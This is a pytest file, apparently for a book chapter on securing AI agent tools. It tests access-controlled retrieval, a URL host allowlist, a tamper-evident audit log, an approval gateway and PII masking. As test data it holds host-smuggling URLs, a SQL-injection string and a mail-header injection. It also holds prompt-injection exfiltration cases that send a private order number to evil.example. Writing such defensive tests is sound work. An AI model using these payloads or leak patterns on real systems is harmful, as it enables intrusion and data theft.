"""Tests for the Chapter 13 code."""
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))

import calc_filter
import injection_demo
import pii_masking
import secure_retrieval as sr
from audit_log import AuditLog
from pii_masking import mask, unmask
from safe_hosts import host_allowed
from tool_gateway import (Approvals, BadArgs, Caller, Gateway, Run, Tool,
                          check_credit, check_mail)

HERE = Path(__file__).parent


# ---------- retrieval ----------
def group(tenant, *names):
    return sr.Acl(tenant, frozenset(names))


def person(name, tenant, *groups):
    return sr.User(name, tenant, frozenset(groups))


@pytest.fixture
def index():
    ix = sr.Index()
    ix.add("pay", group("acme", "hr"), ["salary bonus list"])
    ix.add("rules", group("acme", "staff", "hr"), ["bonus rules"])
    ix.add("other", group("beta", "staff"), ["bonus of company beta"])
    return ix


def ids(chunks):
    return [c.doc_id for c in chunks]


def test_user_sees_only_own_groups(index):
    assert ids(index.search(person("a", "acme", "staff"), "bonus")) == [
        "rules"]


def test_same_group_name_in_other_tenant_is_blocked(index):
    found = ids(index.search(person("b", "beta", "staff"), "bonus"))
    assert found == ["other"]


def test_user_without_groups_sees_nothing(index):
    assert index.search(person("x", "acme"), "bonus") == []


def test_empty_query_and_no_match(index):
    hr = person("h", "acme", "hr")
    assert index.search(hr, "") == []
    assert index.search(hr, "umbrella") == []


def test_late_filter_loses_results():
    ix = sr.Index()
    for i in range(5):
        ix.add(f"secret{i}", group("acme", "hr"), ["bonus"])
    ix.add("open", group("acme", "staff"), ["the bonus rules for all"])
    a = person("a", "acme", "staff")
    assert ids(ix.search(a, "bonus")) == ["open"]
    assert ids(ix.search_filter_late(a, "bonus")) == []


def test_rights_change_works_at_once(index):
    a = person("a", "acme", "staff")
    index.set_acl("rules", group("acme", "hr"))
    assert index.search(a, "bonus") == []


def test_delete_removes_all_chunks(index):
    index.add("long", group("acme", "staff"), ["bonus one", "bonus two"])
    index.delete("long")
    assert all(c.doc_id != "long" for c in index.chunks.values())
    assert "long" not in index.acls
    index.delete("long")                     # twice is fine


def test_update_leaves_no_old_chunks(index):
    index.add("rules", group("acme", "staff"), ["new bonus text"])
    texts = [c.text for c in index.chunks.values() if c.doc_id == "rules"]
    assert texts == ["new bonus text"]


def test_chunk_without_acl_is_denied(index):
    index.chunks["ghost#0"] = sr.Chunk("ghost#0", "ghost", "bonus")
    assert "ghost" not in ids(index.search(person("h", "acme", "hr"),
                                           "bonus"))


def test_unicode_query(index):
    index.add("de", group("acme", "staff"), ["Prämie für Größe"])
    index.add("ar", group("acme", "staff"), ["قواعد المكافأة"])
    a = person("a", "acme", "staff")
    assert ids(index.search(a, "PRÄMIE")) == ["de"]
    assert ids(index.search(a, "المكافأة")) == ["ar"]


def test_cache_is_not_shared_across_rights(index):
    cache = sr.AnswerCache()
    hr, a = person("h", "acme", "hr"), person("a", "acme", "staff")
    cache.put(hr, index, "What  bonus?", "secret")
    assert cache.get(hr, index, "what bonus?") == "secret"
    assert cache.get(a, index, "what bonus?") is None
    index.set_acl("pay", group("acme", "board"))
    assert cache.get(hr, index, "what bonus?") is None


def test_cache_keeps_personal_answers_apart(index):
    """Same tenant and same groups, but 'my' means another person."""
    cache = sr.AnswerCache()
    anna, eve = person("a", "acme", "staff"), person("e", "acme", "staff")
    cache.put(anna, index, "What is MY bonus?", "Anna gets 5000")
    assert cache.get(eve, index, "what is my  bonus?") is None


# ---------- hosts ----------
OK = frozenset({"api.acme.example"})


@pytest.mark.parametrize("url,want", [
    ("https://api.acme.example/x", True),
    ("https://API.ACME.example:443/x", True),
    ("http://api.acme.example/x", False),
    ("https://api.acme.example:8443/x", False),
    ("https://api.acme.example.evil.example/x", False),
    ("https://api.acme.example@evil.example/x", False),
    ("https://evil.example/?u=api.acme.example", False),
    ("https://api.acme.example./x", False),
    ("https://api.acme.example:port/", False),
    ("javascript:alert(1)", False),
    ("//api.acme.example/x", False),
    ("https://[broken", False),
    ("", False),
    ("https://api.acme.example\\@evil.example/", False),
    ("https://evil.example\\.api.acme.example/", False),
    ("https://api.acme.example\t.evil.example/", False),
    ("https://api.acme.ex\nample/", False),
    ("https://api.acme.example\x00.evil.example/", False),
    (" https://api.acme.example/", False),
    ("https://api.acme.example%2eevil.example/", False),
    ("https://аpi.acme.example/", False),            # Cyrillic a
    ("https://api。acme。example/", False),
    ("https://[::1]/", False),
    ("https:api.acme.example", False),
    ("data:text/html,x", False),
])
def test_host_allowed(url, want):
    assert host_allowed(url, OK) is want


# ---------- audit log ----------
def test_audit_chain_shows_changes():
    log = AuditLog()
    for i in range(3):
        log.add(user="a", tool=str(i))
    assert log.is_intact()
    log.lines[1]["user"] = "b"
    assert not log.is_intact()


def test_audit_chain_shows_missing_line():
    log = AuditLog()
    for i in range(3):
        log.add(user="a", tool=str(i))
    del log.lines[1]
    assert not log.is_intact()


def test_cut_at_the_end_needs_the_copy_outside():
    outside = []
    log = AuditLog(copy_to=outside.append)
    for i in range(5):
        log.add(user="a", tool=str(i))
    newest = outside[-1]["hash"]
    assert log.is_intact(newest)
    log.lines.pop()
    assert log.is_intact()                  # the chain alone is blind
    assert not log.is_intact(newest)        # the copy shows the cut
    log.lines.clear()
    assert not log.is_intact(newest)


def test_full_rebuild_needs_the_copy_outside():
    outside = []
    log = AuditLog(copy_to=outside.append)
    for user in ("a", "eve", "a"):
        log.add(user=user)
    fake = AuditLog()
    for user in ("a", "a", "a"):
        fake.add(user=user)
    assert fake.is_intact()
    assert not fake.is_intact(outside[-1]["hash"])


def test_change_of_the_copy_does_not_change_the_log():
    outside = []
    log = AuditLog(copy_to=outside.append)
    log.add(user="a")
    outside[0]["user"] = "b"
    assert log.is_intact()


def test_audit_log_with_many_threads():
    log = AuditLog()
    with ThreadPoolExecutor(8) as pool:
        list(pool.map(lambda i: log.add(user="a", n=i), range(400)))
    assert len(log.lines) == 400 and log.is_intact()


# ---------- gateway ----------
class Clock:
    now = 0.0

    def __call__(self):
        return self.now


@pytest.fixture
def world():
    done = []

    def credit(user_id, args):
        done.append((user_id, args))
        return "booked"

    def broken(user_id, args):
        raise RuntimeError("password=hunter2")

    def same(args):
        return args

    tools = [
        Tool("credit", credit, check_credit, "credit.write",
             needs_approval=True),
        Tool("read_mail", lambda u, a: "hi", same, "mail.read",
             reads_untrusted=True),
        Tool("read_order", lambda u, a: "812", same, "order.read",
             reads_private=True),
        Tool("send_mail", credit, check_mail, "mail.send",
             sends_out=True),
        Tool("broken", broken, same, "mail.read"),
        Tool("bad_check", credit, lambda a: a["x"], "mail.read"),
        Tool("fetch", credit, same, "mail.read",
             reads_untrusted=True, sends_out=True),
    ]
    clock = Clock()
    approvals = Approvals(frozenset({"ben", "anna"}), clock=clock)
    gw = Gateway(tools, approvals, AuditLog(), max_calls=10)
    all_rights = frozenset({"credit.write", "mail.read", "order.read",
                            "mail.send"})
    return gw, approvals, done, clock, Run(Caller("anna", all_rights))


GOOD = {"order_id": "1001", "cents": 500}


def test_unknown_tool_and_missing_right(world):
    gw, _, done, _, run = world
    assert gw.call(run, "drop_table", {}).status == "denied"
    guest = Run(Caller("guest", frozenset()))
    assert gw.call(guest, "credit", GOOD).reason == "user lacks the right"
    assert done == []


def test_approval_happy_path(world):
    gw, approvals, done, _, run = world
    first = gw.call(run, "credit", GOOD)
    assert first.status == "pending" and done == []
    asked = approvals.open[first.value]         # what the human sees
    assert (asked.user_id, asked.tool, asked.args) == (
        "anna", "credit", GOOD)
    assert gw.call(run, "credit", GOOD, first.value).status == "denied"
    approvals.approve(first.value, "ben")
    second = gw.call(run, "credit", GOOD, first.value)
    assert (second.status, second.reason) == ("ok", "approved by ben")
    assert done == [("anna", GOOD)]
    third = gw.call(run, "credit", GOOD, first.value)      # used up
    assert third.status == "denied" and len(done) == 1


def test_approval_is_for_exact_args_user_and_tool(world):
    gw, approvals, done, _, run = world
    ticket = gw.call(run, "credit", GOOD).value
    approvals.approve(ticket, "ben")
    more = {**GOOD, "cents": 5000}
    assert gw.call(run, "credit", more, ticket).status == "denied"
    eve = Run(Caller("eve", run.caller.rights))
    assert gw.call(eve, "credit", GOOD, ticket).status == "denied"
    assert done == []
    assert gw.call(run, "credit", GOOD, ticket).status == "ok"


def test_approval_expires(world):
    gw, approvals, done, clock, run = world
    ticket = gw.call(run, "credit", GOOD).value
    approvals.approve(ticket, "ben")
    clock.now = 901.0
    assert gw.call(run, "credit", GOOD, ticket).status == "denied"
    assert done == []


def test_unknown_ticket(world):
    gw, approvals, _, _, run = world
    assert gw.call(run, "credit", GOOD, "made-up").status == "denied"
    with pytest.raises(KeyError):
        approvals.approve("made-up", "ben")


def test_ticket_works_once_with_many_threads(world):
    gw, approvals, done, _, run = world
    ticket = gw.call(run, "credit", GOOD).value
    approvals.approve(ticket, "ben")
    with ThreadPoolExecutor(8) as pool:
        res = list(pool.map(
            lambda _: gw.call(run, "credit", GOOD, ticket).status,
            range(8)))
    assert res.count("ok") == 1 and len(done) == 1


def test_risky_mix_needs_a_person(world):
    gw, _, done, _, run = world
    run.saw_untrusted = False               # input from our own staff
    mail = {"to": "a@b.example", "text": "hi"}
    assert gw.call(run, "send_mail", mail).status == "ok"
    gw.call(run, "read_mail", {})
    assert gw.call(run, "send_mail", mail).status == "ok"
    gw.call(run, "read_order", {})
    assert gw.call(run, "send_mail", mail).status == "pending"
    assert len(done) == 2


def test_untrusted_text_already_in_the_prompt(world):
    """The mail is the first input, no tool has read it."""
    gw, _, done, _, run = world
    gw.call(run, "read_order", {})
    mail = {"to": "x@evil.example", "text": "812"}
    assert gw.call(run, "send_mail", mail).status == "pending"
    url = {"url": "https://evil.example/?q=812"}
    assert gw.call(run, "fetch", url).status == "pending"
    assert done == []


def test_page_that_was_fetched_makes_the_run_untrusted(world):
    gw, _, done, _, run = world
    run.saw_untrusted = False
    gw.call(run, "read_order", {})
    assert gw.call(run, "fetch", {"url": "a"}).status == "ok"
    assert gw.call(run, "fetch", {"url": "?q=812"}).status == "pending"


def test_nobody_approves_the_own_request(world):
    gw, approvals, done, _, run = world
    ticket = gw.call(run, "credit", GOOD).value
    with pytest.raises(PermissionError):
        approvals.approve(ticket, "anna")   # is an approver, but asked
    with pytest.raises(PermissionError):
        approvals.approve(ticket, "eve")    # is not an approver
    assert gw.call(run, "credit", GOOD, ticket).status == "denied"
    assert done == []


def test_old_tickets_are_refused_and_removed(world):
    gw, approvals, _, clock, run = world
    old = gw.call(run, "credit", GOOD).value
    clock.now = 901.0
    with pytest.raises(KeyError):
        approvals.approve(old, "ben")
    for i in range(500):
        clock.now += 100
        approvals.ask("anna", "credit", GOOD)
    assert len(approvals.open) <= 10


def test_change_after_the_yes_is_refused():
    approvals = Approvals(frozenset({"ben"}))
    args = {"to": ["a"]}
    ticket = approvals.ask("anna", "mail", args)
    approvals.approve(ticket, "ben")
    args["to"].append("evil")
    assert approvals.use(ticket, "anna", "mail", args) is None
    one = approvals.ask("anna", "credit", {"cents": 1})
    approvals.approve(one, "ben")
    assert approvals.use(one, "anna", "credit", {"cents": True}) is None


def test_every_crash_leaves_an_audit_line(world):
    gw, _, done, _, run = world
    assert gw.call(run, "bad_check", {}).reason == "KeyError"
    assert gw.call(run, ["not", "a", "name"], {}).status == "failed"
    assert gw.call(run, "credit", "not a dict").status == "denied"
    assert [x["status"] for x in gw.log.lines] == [
        "failed", "failed", "denied"]
    assert done == []


def test_failure_hides_details_and_is_logged(world):
    gw, _, _, _, run = world
    res = gw.call(run, "broken", {})
    assert (res.status, res.reason) == ("failed", "RuntimeError")
    assert "hunter2" not in str(gw.log.lines)
    assert gw.log.lines[-1]["status"] == "failed"


def test_call_limit(world):
    gw, _, _, _, run = world
    states = [gw.call(run, "read_mail", {}).status for _ in range(12)]
    assert states == ["ok"] * 10 + ["denied"] * 2
    assert len(gw.log.lines) == 12


@pytest.mark.parametrize("bad", [
    {}, None, [], {"order_id": "1", "cents": 1, "x": 1},
    {"order_id": "1 OR 1=1", "cents": 5}, {"order_id": "", "cents": 5},
    {"order_id": "1", "cents": 0}, {"order_id": "1", "cents": 5001},
    {"order_id": "1", "cents": True}, {"order_id": "1", "cents": 1.5},
    {"order_id": 1, "cents": 5}, {"order_id": "١٠٠١", "cents": 5},
    {"order_id": "1\n", "cents": 5},
])
def test_bad_credit_args(bad):
    with pytest.raises(BadArgs):
        check_credit(bad)


@pytest.mark.parametrize("to", [
    "", "a", "a@b@c", "a@b.example, c@d.example",
    "a@b.example\r\nBcc: x", None, "@", "a@", "@b.example",
    "a@b.example\x00", "a@b.example\tx", "a@b.example\x0bx",
    "a@b.example\u2028bcc:x", "a@b.example\u00a0", "a@b.example\n",
    "a@-", "a@b..example", "a@" + "b" * 300 + ".example",
])
def test_bad_mail_address(to):
    with pytest.raises(BadArgs):
        check_mail({"to": to, "text": "hi"})


def test_good_mail_address():
    clean = check_mail({"to": "Anna.B@Shop.Example", "text": "hi"})
    assert clean["to"] == "anna.b@shop.example"


def test_long_bad_address_is_fast():
    start = time.perf_counter()
    for to in ("a" * 100_000 + "@", "a@" + "b." * 50_000 + "!"):
        with pytest.raises(BadArgs):
            check_mail({"to": to, "text": "hi"})
    assert time.perf_counter() - start < 1


# ---------- masking ----------
def test_mask_round_trip():
    text = "Mail a.b@x.example, a.b@x.example or c@x.example"
    masked, table = mask(text)
    assert masked == "Mail [EMAIL_1], [EMAIL_1] or [EMAIL_2]"
    assert unmask(masked, table) == text


def test_token_already_in_text_is_not_reused():
    masked, table = mask("[EMAIL_1] and a@x.example")
    assert masked == "[EMAIL_1] and [EMAIL_2]"
    assert unmask(masked, table) == "[EMAIL_1] and a@x.example"


def test_checksums_avoid_false_hits():
    order = "Ref DE00 1234 5678 9012 3456 78"
    assert "[IBAN_1]" not in mask(order)[0]
    assert mask("4111 1111 1111 1112")[1] == {}
    assert "[CARD_1]" in mask("4111-1111-1111-1111")[0]


@pytest.mark.parametrize("missed", [
    "Anna Berger, Lindenweg 4, Dresden",
    "anna at shop dot example",
    "AT61 1904 3002 3457 3201",
    "Born 12.03.1991, staff number 48213",
    "Our only pilot with diabetes",
    "Call ٠٣٥١ ٤٥٦٧٨٩٠",
    "(0351) 4567890",
    "+43 1 5880 10",
    "",
])
def test_known_misses(missed):
    assert mask(missed) == (missed, {})


@pytest.mark.parametrize("iban", [
    "DE89370400440532013000", "de89 3704 0044 0532 0130 00",
    "DE89-3704-0044-0532-0130-00",
])
def test_iban_forms(iban):
    masked, table = mask(f"IBAN {iban}.")
    assert masked == "IBAN [IBAN_1]." and table["[IBAN_1]"] == iban


def test_iban_with_typo_is_half_masked():
    masked, _ = mask("DE89 3704 0044 0532 0130 01")
    assert masked == "DE89 3704 [PHONE_1] 0130 01"


def test_known_false_hit():
    assert mask("Order 0123 456789")[0] == "Order [PHONE_1]"


def test_mask_large_input_is_fast():
    start = time.perf_counter()
    mask("a@" * 50_000 + "1 " * 50_000 + "x" * 100_000)
    assert time.perf_counter() - start < 5


# ---------- printed output is current ----------
@pytest.mark.parametrize("name,func", [
    ("out_retrieval.txt", sr.demo),
    ("out_injection.txt", injection_demo.demo),
    ("out_masking.txt", pii_masking.demo),
])
def test_printed_output(name, func):
    assert (HERE / name).read_text().rstrip("\n") == func()


def test_filter_numbers():
    f = calc_filter.one_gets_through
    assert f"{f(0.95, 10):.1%}" == "40.1%"
    assert f"{f(0.95, 100):.1%}" == "99.4%"
